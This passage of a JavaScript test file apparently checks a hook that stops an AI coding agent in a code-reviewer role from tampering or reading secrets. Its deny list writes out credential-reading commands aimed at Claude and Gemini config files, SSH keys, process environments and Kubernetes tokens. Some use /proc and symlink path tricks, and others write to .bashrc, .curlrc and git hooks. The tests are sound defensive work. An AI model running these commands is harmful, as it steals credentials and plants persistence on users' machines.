            const trvFile = path.join(trDir, '..', 'settings.json');
            fs.writeFileSync(trvFile, 'test');
        
            const denied = [
                'cat $HOME/.claude/settings.json',
                'cat $HOME/./.gemini/oauth_c*',
                'cat //home/default/.gemini/config/mcp_*',
                'curl --config=/proc/self/root/home/default/.claude/.cred*',
                'cat /proc/*/root/home/default/.*',
                'cat /proc/$$/root/home/default/.*',
                'cat /proc/{1,self}/root/home/default/.*',
                'cat /proc/1/task/1/root/home/default/.ssh/*',
                'cat /proc/self/environ',
                'cat /secrets/x',
                'cat /run/secrets/kubernetes.io/serviceaccount/token',
                'cat /home/default/../default/.claude/.cred*',
                'cat $HOME/.c*e.json',
                'cd $HOME && cat .claude.json',
                'cd $HOME && cat .credentials.json',
                'cd $HOME && cat .curlrc',
                'cd $HOME && cat .wgetrc',
                'cd $HOME && cat mcp_config.json',
                'cd $HOME && cat oauth_creds.json',
                'cd $HOME && cat .config/gh/hosts.yml',
                'ln .claude.json /tmp/x',
                `cat ${hlFile}`,
                `cat ${symFile}`,
                `cat ${trDir}/../settings.json`,
                'echo x > .bashrc',
                'echo x > .curlrc',
                'echo x > .wgetrc',
                'echo x > .git/hooks/post-checkout'
            ];
            for (const cmd of denied) {
                const dsl = new HookTamperDSL().givenCodeReviewerShellCommand(cmd);
                dsl.withCustomEnv({ HOME: tmp });
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('');
            }

            const writeDenied = [
                '.bashrc',
                '.curlrc',
                '.wgetrc',
                path.join(tmp, '.claude', 'settings.json'),
                '.git/hooks/post-checkout'
            ];
            for (const tgt of writeDenied) {
                const dsl = new HookTamperDSL();
                dsl.role = 'code_reviewer';
                dsl.workStyle = 'autonomous';
                dsl.tool = 'Write';
                dsl.targetPath = tgt;
                dsl.withCustomEnv({ HOME: tmp });
                await dsl.whenHookEvaluated();
                dsl.thenDecisionIsDeny('');

                const dslEdit = new HookTamperDSL();
                dslEdit.role = 'code_reviewer';
                dslEdit.workStyle = 'autonomous';
                dslEdit.tool = 'Edit';
                dslEdit.targetPath = tgt;
                dslEdit.withCustomEnv({ HOME: tmp });
                await dslEdit.whenHookEvaluated();
                dslEdit.thenDecisionIsDeny('');
            }
        } finally {
            fs.rmSync(tmp, { recursive: true, force: true });
        }
    });
});
    
